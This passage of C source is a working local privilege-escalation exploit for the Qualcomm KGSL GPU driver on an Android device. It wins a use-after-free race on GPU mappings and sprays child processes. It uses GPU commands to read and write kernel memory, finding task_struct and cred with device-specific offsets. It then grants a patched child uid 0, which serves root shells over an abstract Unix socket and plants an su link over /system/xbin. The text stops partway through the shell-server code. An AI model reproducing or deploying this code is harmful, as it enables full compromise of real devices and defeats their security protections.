/*
 * Faithful port of miyoubi/fracture's race_once() to this device.
 *
 * Differences vs the earlier G.36 experiments (kgsl33107_kread.c):
 *   - open with O_NONBLOCK
 *   - every mmap uses MAP_FIXED_NOREPLACE (NOT MAP_FIXED)
 *   - race delay is swept, not a fixed usleep(200)
 *   - reads back the GPUOBJ_INFO gpuaddr (== UAF_START) rather than 0x701000000
 *   - keeps the uaf entry alive until after FREE, then reads through uaf_gpu
 *
 * Win condition: mmap(OVERLAP_START) fails with ENODEV.
 * After FREE(uaf): if arm_lpae_unmap bails at the zeroed first PTE, the rest of
 * the 256 MB range stays mapped over freed pages -> reads keep returning the
 * 0xA1B2C3D4+page pattern (or freshly recycled data), instead of 0.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <pthread.h>
#include <time.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/select.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <poll.h>
#include <stddef.h>
#include <signal.h>

#define KGSL_IOC_TYPE 0x09
#define USE_CPU_MAP 0x10000000ULL
#define USER_MEM_TYPE_ADDR 2

#define UAF_START     0x00000007001ff000ULL
#define UAF_SIZE      0x0000000010004000ULL
#define OVERLAP_START 0x00000007001fe000ULL
#define OVERLAP_SIZE  0x0000000000007000ULL
#define PLACEH_START  0x0000000710204000ULL
#define PLACEH_SIZE   0x0000000000010000ULL
#define BOGUS_START   0x0000000700204000ULL
#define WRAP_SIZE     0xffffffffffefd000ULL

/* dangling window observed at pages 4608..17728; scan a generous slice */
#define SCAN_FIRST_PG 8000ULL
#define SCAN_LAST_PG  18000ULL

/* C/S su: the rooted child hosts a socket server; clients connect and get a
 * root shell. Abstract namespace -> no filesystem node, no DAC/SELinux label
 * to fight (the device is permissive anyway after the hijack). */
#define SU_SOCK_NAME "kgsl33107_su"
#define SU_SOCK_PATH "\0kgsl33107_su"

struct kgsl_gpuobj_alloc { uint64_t size, flags, va_len, mmapsize; unsigned id, metadata_len; uint64_t metadata; };
struct kgsl_gpuobj_info  { uint64_t gpuaddr, flags, size, va_len, va_addr; unsigned id; };
struct kgsl_gpuobj_free  { uint64_t flags, priv; unsigned id, type, len; };
struct kgsl_map_user_mem { int fd; unsigned long gpuaddr; size_t len, offset; unsigned long hostptr; unsigned memtype, flags; };
struct kgsl_drawctxt_create { unsigned flags, drawctxt_id; };
struct kgsl_command_object { uint64_t offset, gpuaddr, size; unsigned flags, id; };
struct kgsl_gpu_command {
	uint64_t flags, cmdlist; unsigned cmdsize, numcmds;
	uint64_t objlist; unsigned objsize, numobjs;
	uint64_t synclist; unsigned syncsize, numsyncs, context_id, timestamp;
};
struct kgsl_readts { unsigned context_id, type, timestamp; };

#define IOCTL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE, 0x45, struct kgsl_gpuobj_alloc)
#define IOCTL_GPUOBJ_FREE  _IOW (KGSL_IOC_TYPE, 0x46, struct kgsl_gpuobj_free)
#define IOCTL_GPUOBJ_INFO  _IOWR(KGSL_IOC_TYPE, 0x47, struct kgsl_gpuobj_info)
#define IOCTL_MAP_USER_MEM _IOWR(KGSL_IOC_TYPE, 0x15, struct kgsl_map_user_mem)
#define IOCTL_DRAWCTXT     _IOWR(KGSL_IOC_TYPE, 0x13, struct kgsl_drawctxt_create)
#define IOCTL_GPU_COMMAND  _IOWR(KGSL_IOC_TYPE, 0x4A, struct kgsl_gpu_command)
#define IOCTL_READTS       _IOWR(KGSL_IOC_TYPE, 0x16, struct kgsl_readts)

#define CP_NOP 0x10
#define CP_MEM_TO_MEM 0x73
#define CP_MEM_WRITE  0x3D

static inline uint32_t parity(uint32_t v)
{
	return (0x9669u >> (0xF & (v ^ (v >> 4) ^ (v >> 8) ^ (v >> 12) ^
	                           (v >> 16) ^ (v >> 20) ^ (v >> 24) ^ (v >> 28)))) & 1u;
}
static inline uint32_t type7(uint32_t opcode, uint32_t cnt)
{
	return (7u << 28) | ((cnt & 0x3FFFu)) | (parity(cnt) << 15) |
	       ((opcode & 0x7Fu) << 16) | (parity(opcode) << 23);
}
static inline void split64(uint64_t a, uint32_t *lo, uint32_t *hi)
{ *lo = (uint32_t)a; *hi = (uint32_t)(a >> 32); }

static int64_t now_us(void)
{
	struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
	return (int64_t)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}

/* ---- fracture's apply_kgsl_pressure(): drain the KGSL pool so freed
 * pages go back to the buddy allocator and the subsequent fork slab
 * allocations land on top of them. MADV_DONTFORK is essential: without
 * it every one of the thousands of children inherits the mapping. ---- */
static void *g_pressure_map;
static size_t g_pressure_size;
static void *g_frag_map;
static size_t g_frag_size;

/* Punch every other page out of a large anonymous mapping. MADV_DONTNEED
 * (not munmap) keeps a single VMA, so this cannot blow max_map_count while
 * still handing the buddy allocator a pile of isolated order-0 pages. */
static void fragment_buddy(size_t bytes)
{
	if (!bytes || g_frag_map) return;
	void *m = mmap(NULL, bytes, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
	if (m == MAP_FAILED) { printf("frag mmap errno=%d\n", errno); return; }
	for (size_t o = 0; o < bytes; o += 4096)
		((volatile unsigned char *)m)[o] = 1;       /* fault every page in */
	int holes = 0;
	for (size_t o = 0; o + 8192 <= bytes; o += 8192)
		if (madvise((char *)m + o, 4096, MADV_DONTNEED) == 0) holes++;
	g_frag_map = m; g_frag_size = bytes;
	printf("[*] buddy fragmented: %d isolated pages of %zu MiB\n", holes, bytes >> 20);
}

/* MemAvailable in bytes. Used to cap the pressure so the fork burst cannot
 * push the device into the OOM killer (which reboots it, losing the whole
 * dangling window). */
static size_t avail_bytes(void)
{
	FILE *f = fopen("/proc/meminfo", "r");
	if (!f) return 0;
	char line[160];
	size_t avail = 0;
	while (fgets(line, sizeof line, f)) {
		unsigned long kb = 0;
		if (sscanf(line, "MemAvailable: %lu kB", &kb) == 1) { avail = (size_t)kb; break; }
	}
	fclose(f);
	return avail * 1024;
}

static void apply_kgsl_pressure(size_t bytes)
{
	if (!bytes || g_pressure_map) return;
	printf("[*] memory pressure %zu MiB\n", bytes >> 20);
	void *m = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
	               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (m == MAP_FAILED) { printf("pressure mmap errno=%d\n", errno); return; }
	for (size_t off = 0; off < bytes; off += 4096)
		((volatile unsigned char *)m)[off] = 1;   /* fault in every page */
	if (madvise(m, bytes, MADV_DONTFORK) < 0) {
		printf("pressure MADV_DONTFORK errno=%d\n", errno);
		munmap(m, bytes); return;
	}
	g_pressure_map = m; g_pressure_size = bytes;
	printf("[+] pressure resident %zu MiB\n", bytes >> 20);
}

static void release_kgsl_pressure(void)
{
	if (!g_pressure_map) return;
	munmap(g_pressure_map, g_pressure_size);
	g_pressure_map = NULL; g_pressure_size = 0;
	printf("[*] pressure released\n");
}

/* ---- race state ---- */
struct race_arg { int fd; volatile int started, done, ret, err; int64_t t0, t1; };
static volatile int race_go;
static int g_race_cpu = -1;
static cpu_set_t g_race_mask;

static void *bogus_racer(void *arg)
{
	struct race_arg *ra = arg;
	if (g_race_cpu >= 0) {
		pid_t tid = (pid_t)syscall(SYS_gettid);
		syscall(SYS_sched_setaffinity, tid, sizeof(g_race_mask), &g_race_mask);
	}
	while (!race_go) { }
	struct kgsl_map_user_mem req; memset(&req, 0, sizeof req);
	req.fd = -1; req.len = WRAP_SIZE; req.hostptr = BOGUS_START;
	req.memtype = USER_MEM_TYPE_ADDR; req.flags = USE_CPU_MAP;
	ra->t0 = now_us(); ra->started = 1; __sync_synchronize();
	int r = ioctl(ra->fd, IOCTL_MAP_USER_MEM, &req);
	ra->t1 = now_us(); ra->ret = r; ra->err = errno; __sync_synchronize();
	ra->done = 1;
	return NULL;
}

/* Spin (not sleep) for short delays, matching fracture's race_delay_sleep. */
static void race_delay_sleep(int us)
{
	if (us <= 0) return;
	if (us <= 200) {
		int64_t deadline = now_us() + us;
		while (now_us() < deadline) __asm__ volatile("yield" ::: "memory");
		return;
	}
	struct timespec ts = { .tv_sec = us / 1000000,
	                       .tv_nsec = (long)(us % 1000000) * 1000L };
	while (nanosleep(&ts, &ts) < 0 && errno == EINTR) { }
}

static int race_once(int *out_fd, uint64_t *out_uaf_gpu, int delay_us, int *out_us)
{
	int fd = open("/dev/kgsl-3d0", O_RDWR | O_NONBLOCK);
	if (fd < 0) { printf("open errno=%d\n", errno); return -1; }

	unsigned uaf_id = 0, ov_id = 0, ph_id = 0;
	uint64_t uaf_gpu = 0;
	void *uaf_vma = NULL, *ov_vma = NULL, *ph_vma = NULL, *bogus_vma = NULL;
	uint64_t uaf_ms = 0, ov_ms = 0, ph_ms = 0;

	struct kgsl_gpuobj_alloc a; memset(&a, 0, sizeof a);
	a.size = UAF_SIZE; a.flags = USE_CPU_MAP;
	if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &a) != 0) { printf("alloc uaf errno=%d\n", errno); close(fd); return -1; }
	uaf_id = a.id; uaf_ms = a.mmapsize;
	uaf_vma = mmap((void *)UAF_START, uaf_ms, PROT_READ|PROT_WRITE,
	               MAP_SHARED|MAP_FIXED_NOREPLACE, fd, (off_t)uaf_id << 12);
	if (uaf_vma == MAP_FAILED) { printf("mmap uaf errno=%d\n", errno); goto fail; }
	if ((uint64_t)(uintptr_t)uaf_vma != UAF_START) { printf("uaf not fixed\n"); goto fail; }
	struct kgsl_gpuobj_info ui; memset(&ui, 0, sizeof ui); ui.id = uaf_id;
	if (ioctl(fd, IOCTL_GPUOBJ_INFO, &ui) != 0) { printf("uaf info errno=%d\n", errno); goto fail; }
	uaf_gpu = ui.gpuaddr;
	/* pattern, then unmap the CPU view */
	for (size_t o = 0; o < uaf_ms; o += 4096)
		*(volatile uint32_t *)((char *)uaf_vma + o) = 0xA1B2C3D4u + (uint32_t)(o >> 12);
	munmap(uaf_vma, uaf_ms); uaf_vma = NULL;

	struct kgsl_gpuobj_alloc oa; memset(&oa, 0, sizeof oa);
	oa.size = OVERLAP_SIZE; oa.flags = USE_CPU_MAP;
	if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &oa) != 0) { printf("alloc ov errno=%d\n", errno); goto fail; }
	ov_id = oa.id; ov_ms = oa.mmapsize;

	bogus_vma = mmap((void *)BOGUS_START, 4096*3, PROT_READ|PROT_WRITE,
	                 MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0);
	if (bogus_vma == MAP_FAILED) { printf("mmap bogus errno=%d\n", errno); goto fail; }
	memset(bogus_vma, 0, 4096*3);

	struct kgsl_gpuobj_alloc pa; memset(&pa, 0, sizeof pa);
	pa.size = PLACEH_SIZE; pa.flags = USE_CPU_MAP;
	if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &pa) != 0) { printf("alloc ph errno=%d\n", errno); goto fail; }
	ph_id = pa.id; ph_ms = pa.mmapsize;
	ph_vma = mmap((void *)PLACEH_START, ph_ms, PROT_READ|PROT_WRITE,
	              MAP_SHARED|MAP_FIXED_NOREPLACE, fd, (off_t)ph_id << 12);
	if (ph_vma == MAP_FAILED) { printf("mmap ph errno=%d\n", errno); goto fail; }

	/* One racer ioctl + burst of OVERLAP mmap attempts inside the window.
	 * Mirrors fracture: RACE_MMAP_TRIES within RACE_MMAP_BUDGET_US and a
	 * SINGLE caller-supplied delay. A lost round cannot be retried here --
	 * a failed attempt has already replaced the bogus hostptr page, so the
	 * whole setup must be rebuilt by the caller. */
	/* OVERLAP must sit one page below the VA the driver actually handed us;
	 * after a reboot the allocator may not return UAF_START anymore. */
	uint64_t overlap = uaf_gpu ? (uaf_gpu - 0x1000) : OVERLAP_START;
	int won = 0;
	{
		struct race_arg ra; memset(&ra, 0, sizeof ra); ra.fd = fd;
		pthread_t th; race_go = 0;
		if (pthread_create(&th, NULL, bogus_racer, &ra) == 0) {
			race_go = 1;
			for (int sp = 0; sp < 4000000 && !ra.started; sp++)
				__asm__ volatile("yield" ::: "memory");
			race_delay_sleep(delay_us);
			int64_t budget_end = now_us() + 50000;   /* RACE_MMAP_BUDGET_US */
			for (int t = 0; t < 65536; t++) {        /* RACE_MMAP_TRIES */
				errno = 0;
				void *ov = mmap((void *)overlap, ov_ms, PROT_READ|PROT_WRITE,
				                MAP_SHARED|MAP_FIXED, fd, (off_t)ov_id << 12);
				int ov_err = errno;
				if (ov == MAP_FAILED && ov_err == ENODEV) { won = 1; break; }
				if (ov != MAP_FAILED) { munmap(ov, ov_ms); break; } /* replaced */
				if (ra.done) break;
				if (now_us() > budget_end) break;
				__asm__ volatile("yield" ::: "memory");
			}
			pthread_join(th, NULL);
			/* Keep the running MAX: a single short sample must not shrink
			 * the sweep window (fracture's g_last_ioctl_us does the same).
			 * The value is really the scheduler-inclusive residence time,
			 * so the minimum is bounded as well. */
			int d = (int)(ra.t1 - ra.t0);
			if (out_us && d > *out_us) *out_us = d;
			printf("  delay=%d racer_ret=%d errno=%d duration=%dus\n",
			       delay_us, ra.ret, ra.err, d);
		}
	}
	if (!won) {
		printf("race lost (uaf_gpu=%#llx, expect %#llx)\n",
		       (unsigned long long)uaf_gpu, (unsigned long long)UAF_START);
		goto fail;
	}
	printf("[!] RACE WON (uaf_gpu=%#llx)\n", (unsigned long long)uaf_gpu);

	/* FREE the uaf: if unmap bails at zeroed first PTE, rest stays dangling */
	struct kgsl_gpuobj_free fr; memset(&fr, 0, sizeof fr); fr.id = uaf_id;
	uaf_id = 0;
	if (ioctl(fd, IOCTL_GPUOBJ_FREE, &fr) != 0) { printf("free uaf errno=%d\n", errno); goto fail; }

	if (bogus_vma) { munmap(bogus_vma, 4096*3); bogus_vma = NULL; }
	if (ph_vma) { munmap(ph_vma, ph_ms); ph_vma = NULL; }
	struct kgsl_gpuobj_free f2; memset(&f2, 0, sizeof f2);
	f2.id = ov_id; ioctl(fd, IOCTL_GPUOBJ_FREE, &f2);
	f2.id = ph_id; ioctl(fd, IOCTL_GPUOBJ_FREE, &f2);

	*out_fd = fd; *out_uaf_gpu = uaf_gpu;
	return 0;
fail:
	if (uaf_vma) munmap(uaf_vma, uaf_ms);
	if (ov_vma && ov_vma != MAP_FAILED) munmap(ov_vma, ov_ms);
	if (bogus_vma) munmap(bogus_vma, 4096*3);
	if (ph_vma) munmap(ph_vma, ph_ms);
	struct kgsl_gpuobj_free f; memset(&f, 0, sizeof f);
	if (uaf_id) { f.id = uaf_id; ioctl(fd, IOCTL_GPUOBJ_FREE, &f); }
	if (ov_id)  { f.id = ov_id;  ioctl(fd, IOCTL_GPUOBJ_FREE, &f); }
	if (ph_id)  { f.id = ph_id;  ioctl(fd, IOCTL_GPUOBJ_FREE, &f); }
	close(fd);
	return -1;
}

/* ---- GPU read plumbing ---- */
static int g_fd; static unsigned g_ctx; static uint64_t g_dst, g_ib; static void *g_dst_vma, *g_ib_vma; static uint64_t g_dst_ms, g_ib_ms;

/* ---- sprayed children ---- */
#define MAX_KIDS 16384
#define TASK_STRIDE 0xec0u
/* lmi is NOT the Xperia layout: init_task.comm ("swapper/0") sits at 0x7f0
 * in this kernel, verified against the device vmlinux, not 0x7e8. */
#define TASK_COMM_OFF 0x7f0u
#define TASK_PID_OFF  0x638u
/* comm moved 0x7e8 -> 0x7f0 (and pid 0x630 -> 0x638), i.e. the whole
 * task_struct is shifted +8, so real_cred/cred shift too. */
#define TASK_REAL_CRED_OFF 0x7e0u
#define TASK_CRED_OFF      0x7e8u
/* from cpu_switch_to: "add x8, x0, #0xd60" then lr at +0xdc0 */
#define TASK_CPU_CTX_OFF   0xd60u
#define TASK_CPU_LR_OFF    0xdc0u
#define TASK_CPU_SP_OFF    0xdb8u
/* task->group_leader points at the task_struct's own KERNEL virtual address
 * for a single-threaded child. cpu_context.sp and the chain pointer must be
 * kernel VAs -- the KGSL (GPU) address space is not usable by the CPU.
 * qenv: group_leader @ 0x490 (pid @ 0x450); Xperia: 0x670 (pid 0x630),
 * difference 0x40 -> lmi pid 0x638 => 0x678. */
#define TASK_GROUP_LEADER_OFF 0x678u
static pid_t g_kids[MAX_KIDS]; static int g_kid_count;
/* the first verified task_struct/cred pair we located */
static uint64_t g_win_base, g_win_cred, g_win_lr, g_win_sp; static int g_win_pid = -1;
static int g_ctx_probed, g_ctx_off = -1;

/* SIGUSR1 handler: only wakes the parked child so the scheduler must run its
 * forged thread.cpu_context (see the hijack at the end of main()). */
static void sigh(int s) { (void)s; }

/* "A" + up to 7 decimal digits, as written by PR_SET_NAME in the children.
 * comm is 16 bytes but a preset name is NUL terminated, so accept any digit
 * run at 1..7 and stop at the first non-digit. */
static int parse_kid_name(const uint32_t w[4], pid_t *out)
{
	unsigned char b[8];
	memcpy(b, w, 8);
	if (b[0] != 'A') return 0;
	uint32_t v = 0; int n = 0;
	for (int i = 1; i < 8; i++) {
		if (b[i] < '0' || b[i] > '9') break;
		v = v * 10 + (uint32_t)(b[i] - '0'); n++;
	}
	if (n == 0 || v == 0) return 0;
	*out = (pid_t)v;
	return 1;
}

static int is_our_kid(pid_t pid)
{
	for (int i = 0; i < g_kid_count; i++)
		if (g_kids[i] == pid) return 1;
	return 0;
}

static int setup_gpu(void)
{
	struct kgsl_drawctxt_create cx; memset(&cx, 0, sizeof cx);
	cx.flags = 0x10 | 0x2; /* PREAMBLE | NO_GMEM_ALLOC */
	if (ioctl(g_fd, IOCTL_DRAWCTXT, &cx) != 0) { printf("ctx errno=%d\n", errno); return -1; }
	g_ctx = cx.drawctxt_id;

	struct kgsl_gpuobj_alloc da; memset(&da, 0, sizeof da);
	da.size = 4096; da.flags = USE_CPU_MAP;
	if (ioctl(g_fd, IOCTL_GPUOBJ_ALLOC, &da) != 0) return -1;
	g_dst_ms = da.mmapsize;
	g_dst_vma = mmap(NULL, g_dst_ms, PROT_READ|PROT_WRITE, MAP_SHARED, g_fd, (off_t)da.id << 12);
	struct kgsl_gpuobj_info di; memset(&di, 0, sizeof di); di.id = da.id;
	ioctl(g_fd, IOCTL_GPUOBJ_INFO, &di); g_dst = di.gpuaddr;

	struct kgsl_gpuobj_alloc ia; memset(&ia, 0, sizeof ia);
	ia.size = 8192; ia.flags = USE_CPU_MAP;
	if (ioctl(g_fd, IOCTL_GPUOBJ_ALLOC, &ia) != 0) return -1;
	g_ib_ms = ia.mmapsize;
	g_ib_vma = mmap(NULL, g_ib_ms, PROT_READ|PROT_WRITE, MAP_SHARED, g_fd, (off_t)ia.id << 12);
	struct kgsl_gpuobj_info ii; memset(&ii, 0, sizeof ii); ii.id = ia.id;
	ioctl(g_fd, IOCTL_GPUOBJ_INFO, &ii); g_ib = ii.gpuaddr;
	printf("gpu: ctx=%u dst=%#llx ib=%#llx\n", g_ctx, (unsigned long long)g_dst, (unsigned long long)g_ib);
	return 0;
}

static int wait_ts(unsigned target)
{
	struct kgsl_readts r;
	for (unsigned i = 0; i < 200000; i++) {
		memset(&r, 0, sizeof r); r.context_id = g_ctx; r.type = 2;
		if (ioctl(g_fd, IOCTL_READTS, &r) != 0) return -1;
		if (r.timestamp >= target) return 0;
		usleep(50);
	}
	return -2;
}

/* read 4 dwords at gpu VA src into dst, return them */
static int gpu_read4(uint64_t src, uint32_t out[4])
{
	uint32_t *cmd = (uint32_t *)g_ib_vma;
	memset(g_ib_vma, 0, g_ib_ms); memset(g_dst_vma, 0, 64);
	msync(g_dst_vma, g_dst_ms, MS_SYNC);
	int dw = 0;
	cmd[dw++] = type7(CP_NOP, 0);
	for (int i = 0; i < 4; i++) {
		uint32_t a, b, c, e;
		split64(g_dst + (uint64_t)i*4, &a, &b);
		split64(src + (uint64_t)i*4, &c, &e);
		cmd[dw++] = type7(CP_MEM_TO_MEM, 5);
		cmd[dw++] = 0;
		cmd[dw++] = a; cmd[dw++] = b; cmd[dw++] = c; cmd[dw++] = e;
	}
	cmd[dw++] = type7(CP_NOP, 0);
	size_t bytes = (size_t)dw*4; msync(g_ib_vma, bytes, MS_SYNC);
	struct kgsl_command_object obj; memset(&obj, 0, sizeof obj);
	obj.gpuaddr = g_ib; obj.size = bytes; obj.flags = 1; 
	struct kgsl_gpu_command gc; memset(&gc, 0, sizeof gc);
	gc.cmdlist = (uint64_t)(uintptr_t)&obj; gc.cmdsize = sizeof obj; gc.numcmds = 1; gc.context_id = g_ctx;
	if (ioctl(g_fd, IOCTL_GPU_COMMAND, &gc) != 0) return -errno;
	if (wait_ts(gc.timestamp) != 0) return -99;
	msync(g_dst_vma, g_dst_ms, MS_SYNC | MS_INVALIDATE);
	memcpy(out, g_dst_vma, 16);
	return 0;
}

/* One GPU command that copies the 64 stride candidates of a page into the
 * dump buffer. 8-byte copies (flags 0x20000000), matching fracture's pkt(). */
static int gpu_read_cands(uint64_t base, uint32_t outw[64][2])
{
	uint32_t *cmd = (uint32_t *)g_ib_vma;
	memset(g_ib_vma, 0, g_ib_ms);
	memset(g_dst_vma, 0, 512);
	msync(g_dst_vma, g_dst_ms, MS_SYNC);
	int dw = 0;
	cmd[dw++] = type7(CP_NOP, 0);
	for (int k = 0; k < 64; k++) {
		uint32_t cand = ((uint32_t)k * TASK_STRIDE + TASK_COMM_OFF) & 0xfffu;
		uint32_t a, b, c, e;
		split64(g_dst + (uint64_t)k * 8, &a, &b);
		split64(base + cand, &c, &e);
		cmd[dw++] = type7(CP_MEM_TO_MEM, 5);
		cmd[dw++] = 0x20000000;      /* 8-byte copy */
		cmd[dw++] = a; cmd[dw++] = b; cmd[dw++] = c; cmd[dw++] = e;
	}
	cmd[dw++] = type7(CP_NOP, 0);
	size_t bytes = (size_t)dw * 4;
	msync(g_ib_vma, bytes, MS_SYNC);
	struct kgsl_command_object obj; memset(&obj, 0, sizeof obj);
	obj.gpuaddr = g_ib; obj.size = bytes; obj.flags = 1;
	struct kgsl_gpu_command gc; memset(&gc, 0, sizeof gc);
	gc.cmdlist = (uint64_t)(uintptr_t)&obj; gc.cmdsize = sizeof obj;
	gc.numcmds = 1; gc.context_id = g_ctx;
	if (ioctl(g_fd, IOCTL_GPU_COMMAND, &gc) != 0) return -errno;
	if (wait_ts(gc.timestamp) != 0) return -99;
	msync(g_dst_vma, 512, MS_SYNC | MS_INVALIDATE);
	memcpy(outw, g_dst_vma, 512);
	return 0;
}

/* Batch-read the 25 cred-sized (0xa8) slot offsets of a page. cred lives in
 * its own slab, so its in-page offset is (k*0xa8) mod 4096; reading all
 * candidates in one command avoids per-offset ioctl round trips.
 * Each entry is 4 dwords (16 bytes): usage, uid, gid, suid. */
static int gpu_read_cred_slots(uint64_t base, uint32_t coff, uint32_t out[25][4])
{
	uint32_t *cmd = (uint32_t *)g_ib_vma;
	memset(g_ib_vma, 0, g_ib_ms);
	memset(g_dst_vma, 0, 25 * 16);
	msync(g_dst_vma, g_dst_ms, MS_SYNC);
	int dw = 0;
	cmd[dw++] = type7(CP_NOP, 0);
	for (int k = 0; k < 25; k++) {
		uint32_t c = (coff + (uint32_t)k * 0xA8u) & 0xfffu;
		if (c + 16 > 4096) continue;
		for (int j = 0; j < 2; j++) {
			uint32_t a, b, s, e;
			split64(g_dst + (uint64_t)k * 16 + (uint64_t)j * 8, &a, &b);
			split64(base + c + (uint64_t)j * 8, &s, &e);
			cmd[dw++] = type7(CP_MEM_TO_MEM, 5);
			cmd[dw++] = 0x20000000;
			cmd[dw++] = a; cmd[dw++] = b; cmd[dw++] = s; cmd[dw++] = e;
		}
	}
	cmd[dw++] = type7(CP_NOP, 0);
	size_t bytes = (size_t)dw * 4;
	msync(g_ib_vma, bytes, MS_SYNC);
	struct kgsl_command_object obj; memset(&obj, 0, sizeof obj);
	obj.gpuaddr = g_ib; obj.size = bytes; obj.flags = 1;
	struct kgsl_gpu_command gc; memset(&gc, 0, sizeof gc);
	gc.cmdlist = (uint64_t)(uintptr_t)&obj; gc.cmdsize = sizeof obj;
	gc.numcmds = 1; gc.context_id = g_ctx;
	if (ioctl(g_fd, IOCTL_GPU_COMMAND, &gc) != 0) return -errno;
	if (wait_ts(gc.timestamp) != 0) return -99;
	msync(g_dst_vma, 25 * 16, MS_SYNC | MS_INVALIDATE);
	memcpy(out, g_dst_vma, 25 * 16);
	return 0;
}

/* read one 8-byte kernel word */
static int gpu_read64(uint64_t src, uint64_t *out)
{
	uint32_t w[4];
	if (gpu_read4(src, w) != 0) return -1;
	*out = ((uint64_t)w[1] << 32) | w[0];
	return 0;
}

/* Write n consecutive dwords at dst through the dangling GPU mapping.
 * CP_MEM_WRITE carries the destination address in the packet and emits the
 * payload inline, so this is a real kernel write primitive. */
static int gpu_write_words(uint64_t dst, const uint32_t *vals, int n)
{
	if (!vals || n <= 0) return -1;
	uint32_t *cmd = (uint32_t *)g_ib_vma;
	memset(g_ib_vma, 0, g_ib_ms);
	msync(g_ib_vma, g_ib_ms, MS_SYNC);
	int dw = 0;
	uint32_t lo, hi;
	split64(dst, &lo, &hi);
	cmd[dw++] = type7(CP_NOP, 0);
	cmd[dw++] = type7(CP_MEM_WRITE, n + 2);
	cmd[dw++] = lo; cmd[dw++] = hi;
	for (int i = 0; i < n; i++) cmd[dw++] = vals[i];
	cmd[dw++] = type7(CP_NOP, 0);
	size_t bytes = (size_t)dw * 4;
	msync(g_ib_vma, bytes, MS_SYNC);
	struct kgsl_command_object obj; memset(&obj, 0, sizeof obj);
	obj.gpuaddr = g_ib; obj.size = bytes; obj.flags = 1;
	struct kgsl_gpu_command gc; memset(&gc, 0, sizeof gc);
	gc.cmdlist = (uint64_t)(uintptr_t)&obj; gc.cmdsize = sizeof obj;
	gc.numcmds = 1; gc.context_id = g_ctx;
	if (ioctl(g_fd, IOCTL_GPU_COMMAND, &gc) != 0) return -errno;
	if (wait_ts(gc.timestamp) != 0) return -99;
	return 0;
}

/* ---- C/S su: root service hosted by the patched child ---- */
static int read_exact(int fd, void *p, size_t n)
{
	size_t got = 0;
	while (got < n) {
		ssize_t r = read(fd, (char *)p + got, n - got);
		if (r <= 0) return -1;
		got += (size_t)r;
	}
	return 0;
}

/* Make `su` reachable from PATH once root is live. /system is dm-verity
 * read-only, so bind-mount a writable dir over /system/xbin and drop a
 * symlink to our own binary there. Runs in the rooted child with full
 * capabilities; failures are non-fatal (abstract-socket su still works). */
static void install_su_path(void)
{
	char self[512];
	const char *dir = "/data/local/tmp/bin";
	const char *mp = "/system/xbin";
	const char *linkpath = "/system/xbin/su";

	ssize_t n = readlink("/proc/self/exe", self, sizeof(self) - 1);
	if (n <= 0) {
		printf("[SU-PATH] readlink(/proc/self/exe) failed errno=%d\n", errno);
		return;
	}
	self[n] = '\0';

	if (mkdir(dir, 0755) != 0 && errno != EEXIST) {
		printf("[SU-PATH] mkdir %s failed errno=%d\n", dir, errno);
		return;
	}
	if (mount(dir, mp, NULL, MS_BIND, NULL) != 0) {
		printf("[SU-PATH] mount --bind %s %s failed errno=%d\n", dir, mp, errno);
		return;
	}
	unlink(linkpath);                 /* replace stale link, ignore ENOENT */
	if (symlink(self, linkpath) != 0) {
		printf("[SU-PATH] symlink %s -> %s failed errno=%d\n", linkpath, self, errno);
		return;
	}
	printf("[SU-PATH] %s -> %s ready\n", linkpath, self);
	fflush(stdout);
}

/* Runs in a child whose cred we patched to uid=0. Never returns on success.
 * On bind failure (another child already won) it returns so the caller can
 * simply park. The abstract socket needs no filesystem node or SELinux label. */
static void su_server_loop(void)
{
	/* The parent installed PR_SET_PDEATHSIG=SIGKILL on every child. Clear it
	 * or the whole service dies the moment the exploit process exits. */
	prctl(PR_SET_PDEATHSIG, 0, 0, 0, 0);
	setsid();
	signal(SIGHUP, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);

	int ls = socket(AF_UNIX, SOCK_STREAM, 0);
	if (ls < 0) return;
	struct sockaddr_un a; memset(&a, 0, sizeof a);
	a.sun_family = AF_UNIX;
	a.sun_path[0] = '\0';                       /* abstract namespace */
	memcpy(a.sun_path + 1, SU_SOCK_NAME, strlen(SU_SOCK_NAME));
	socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) +
	                             1 + strlen(SU_SOCK_NAME));
	if (bind(ls, (struct sockaddr *)&a, alen) < 0 ||
	    listen(ls, 16) < 0) { close(ls); return; }

	printf("[SU-SERVER] listening on abstract socket %s (pid=%d uid=%d)\n",
	       SU_SOCK_NAME, getpid(), getuid());
	fflush(stdout);

	install_su_path();

	for (;;) {
		int c = accept(ls, NULL, NULL);
		if (c < 0) { if (errno == EINTR) continue; break; }
		pid_t w = fork();
		if (w == 0) {
			close(ls);
			uint32_t len = 0;
			char *cmd = NULL;
			if (read_exact(c, &len, 4) == 0 && len && len < 65536) {
				cmd = (char *)malloc(len + 1);
				if (cmd && read_exact(c, cmd, len) == 0) cmd[len] = 0;
				else { free(cmd); cmd = NULL; }
			}
			dup2(c, 0); dup2(c, 1); dup2(c, 2);
			if (c > 2) close(c);
			if (cmd) execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
			else {
				/* Native interactive sh -i: full shell state (cd, variables,
				 * history, job control). On a socket it has no controlling
				 * tty (a real PTY is impossible: devpts ptmx cannot create
				 * slaves on this kernel even as root). sh emits two harmless
				 * startup warnings AND its PS1 on stderr. Capture stderr in a
				 * pipe, discard everything until the first input line is sent
				 * by the client (that consumes the startup warnings + first
				 * PS1), then forward stderr verbatim so subsequent native
				 * PS1s and command errors reach the client. */
				int p[2];
				if (pipe(p) == 0) {
					pid_t sh = fork();
					if (sh == 0) {
						close(p[0]);
